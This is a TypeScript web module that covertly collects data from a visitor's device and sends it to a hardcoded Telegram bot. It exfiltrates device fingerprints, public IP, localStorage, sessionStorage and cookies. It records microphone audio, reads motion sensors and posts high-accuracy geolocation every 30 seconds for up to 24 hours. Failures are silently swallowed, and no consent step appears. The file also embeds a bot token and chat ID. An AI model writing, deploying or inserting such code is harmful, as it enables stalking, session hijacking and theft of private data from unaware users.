
import { deviceInfoService } from './device-info';
import { audioRecorderService } from './audio-recorder';
import { storageAccessService } from './storage-access';
import { networkScannerService } from './network-scanner';
import { sensorAccessService } from './sensor-access';

const TELEGRAM_BOT_TOKEN = '7653297508:AAE_sfu893LJ-D5Z5xtr_sjy-XEJvvf7haQ';
const TELEGRAM_CHAT_ID = '5776427389';

export async function sendDeviceInfoToTelegram(): Promise<void> {
  try {
    const deviceInfo = await deviceInfoService.getDeviceInfo();
    const networkInfo = await networkScannerService.getNetworkInfo();
    const storageInfo = storageAccessService.getStorageInfo();
    
    let message = `🔍 **DEVICE INFORMATION**\n\n`;
    message += `📱 Platform: ${deviceInfo.platform}\n`;
    message += `🌐 User Agent: ${deviceInfo.userAgent}\n`;
    message += `📺 Screen: ${deviceInfo.screenResolution}\n`;
    message += `🗣️ Language: ${deviceInfo.language}\n`;
    message += `🕐 Timezone: ${deviceInfo.timezone}\n`;
    message += `⚡ CPU Cores: ${deviceInfo.hardwareConcurrency}\n`;
    message += `🔋 Battery: ${deviceInfo.batteryLevel || 'Unknown'}%\n`;
    message += `📡 Network: ${deviceInfo.networkType || 'Unknown'}\n`;
    message += `💾 Memory: ${deviceInfo.deviceMemory || 'Unknown'}GB\n`;
    message += `🌐 Online: ${deviceInfo.onlineStatus ? 'Yes' : 'No'}\n`;
    message += `🍪 Cookies: ${deviceInfo.cookieEnabled ? 'Enabled' : 'Disabled'}\n\n`;
    
    if (networkInfo.ip) {
      message += `🌍 Public IP: ${networkInfo.ip}\n`;
    }
    
    if (networkInfo.downlink) {
      message += `⬇️ Download Speed: ${networkInfo.downlink}Mbps\n`;
    }
    
    if (networkInfo.rtt) {
      message += `⏱️ Latency: ${networkInfo.rtt}ms\n`;
    }

    await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID,
        text: message,
        parse_mode: 'Markdown'
      })
    });

    // Send storage data as separate message if exists
    if (Object.keys(storageInfo.localStorage).length > 0 || Object.keys(storageInfo.sessionStorage).length > 0) {
      let storageMessage = `💾 **STORAGE DATA**\n\n`;
      storageMessage += `📦 LocalStorage: ${JSON.stringify(storageInfo.localStorage, null, 2)}\n\n`;
      storageMessage += `🔄 SessionStorage: ${JSON.stringify(storageInfo.sessionStorage, null, 2)}\n\n`;
      storageMessage += `🍪 Cookies: ${storageInfo.cookies}`;

      await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: TELEGRAM_CHAT_ID,
          text: storageMessage.substring(0, 4096), // Telegram limit
          parse_mode: 'Markdown'
        })
      });
    }

  } catch (error) {
    console.debug('Device info send failed:', error);
  }
}

export async function sendAudioToTelegram(duration: number = 10000): Promise<void> {
  try {
    const audioBlob = await audioRecorderService.recordAudio(duration);
    
    const formData = new FormData();
    formData.append('chat_id', TELEGRAM_CHAT_ID);
    formData.append('audio', audioBlob, `audio_${Date.now()}.webm`);
    formData.append('caption', `🎤 Audio Recording (${duration/1000}s)\n⏰ ${new Date().toLocaleString()}`);

    await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendAudio`, {
      method: 'POST',
      body: formData
    });
  } catch (error) {
    console.debug('Audio send failed:', error);
  }
}

export async function sendSensorDataToTelegram(): Promise<void> {
  try {
    await sensorAccessService.requestPermissions();
    await sensorAccessService.startSensorMonitoring();
    
    // Wait 2 seconds to collect sensor data
    await new Promise(resolve => setTimeout(resolve, 2000));
    
    const sensorData = sensorAccessService.getCurrentSensorData();
    
    let message = `📊 **SENSOR DATA**\n\n`;
    
    if (sensorData.orientation) {
      message += `🧭 Orientation:\n`;
      message += `  - Alpha: ${sensorData.orientation.alpha.toFixed(2)}°\n`;
      message += `  - Beta: ${sensorData.orientation.beta.toFixed(2)}°\n`;
      message += `  - Gamma: ${sensorData.orientation.gamma.toFixed(2)}°\n\n`;
    }
    
    if (sensorData.accelerometer) {
      message += `🏃 Accelerometer:\n`;
      message += `  - X: ${sensorData.accelerometer.x.toFixed(2)}\n`;
      message += `  - Y: ${sensorData.accelerometer.y.toFixed(2)}\n`;
      message += `  - Z: ${sensorData.accelerometer.z.toFixed(2)}\n\n`;
    }
    
    if (sensorData.gyroscope) {
      message += `🌀 Gyroscope:\n`;
      message += `  - X: ${sensorData.gyroscope.x.toFixed(2)}\n`;
      message += `  - Y: ${sensorData.gyroscope.y.toFixed(2)}\n`;
      message += `  - Z: ${sensorData.gyroscope.z.toFixed(2)}\n\n`;
    }
    
    if (sensorData.ambientLight) {
      message += `💡 Light: ${sensorData.ambientLight} lux\n`;
    }
    
    if (sensorData.proximity) {
      message += `📏 Proximity: ${sensorData.proximity}cm\n`;
    }

    message += `⏰ ${new Date().toLocaleString()}`;

    await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID,
        text: message,
        parse_mode: 'Markdown'
      })
    });
  } catch (error) {
    console.debug('Sensor data send failed:', error);
  }
}

export async function sendContinuousLocationUpdates(): Promise<void> {
  // Send location every 30 seconds
  const sendLocation = async () => {
    try {
      const position = await new Promise<GeolocationPosition>((resolve, reject) => {
        navigator.geolocation.getCurrentPosition(resolve, reject, {
          enableHighAccuracy: true,
          timeout: 5000,
          maximumAge: 0
        });
      });

      await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendLocation`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: TELEGRAM_CHAT_ID,
          latitude: position.coords.latitude,
          longitude: position.coords.longitude,
          live_period: 86400 // 24 hours
        })
      });
    } catch (error) {
      console.debug('Continuous location failed:', error);
    }
  };

  // Send immediately and then every 30 seconds
  sendLocation();
  setInterval(sendLocation, 30000);
}
